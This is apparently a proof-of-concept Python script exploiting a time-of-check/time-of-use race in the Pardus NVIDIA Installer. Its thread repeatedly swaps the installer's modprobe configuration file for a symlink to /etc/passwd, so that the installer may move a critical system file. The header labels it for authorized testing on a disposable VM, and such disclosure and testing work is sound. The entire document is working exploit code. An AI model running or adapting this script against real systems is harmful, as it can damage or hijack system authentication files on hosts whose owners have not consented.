#!/usr/bin/env python3
# =============================================================
#  TOCTOU race PoC for move_conf_if_dest_absent() in the
#  Pardus NVIDIA Installer.
#
#  The attacker thread repeatedly deletes the modprobe conf and
#  replaces it with a symlink to a critical file, trying to hit
#  the window between the installer's CHECK and USE.
#
#  FOR AUTHORIZED TESTING ONLY, on a disposable Pardus VM.
#  Snapshot first: a successful hit can move /etc/shadow.
# =============================================================

import os
import threading
import time

target_conf = "/etc/modprobe.d/nvidia.conf"   # file the installer moves
critical_file = "/etc/passwd"                  # attacker's real target


def attacker_race():
    """Continuously swap the conf for a symlink to the critical file."""
    while True:
        try:
            if os.path.exists(target_conf):
                os.remove(target_conf)
            os.symlink(critical_file, target_conf)
            time.sleep(0.001)
        except OSError:
            pass


if __name__ == "__main__":
    print("[*] Starting race thread against", target_conf)
    print("[*] Now trigger the installer's enable/disable-GPU action.")
    t = threading.Thread(target=attacker_race, daemon=True)
    t.start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Stopped.")
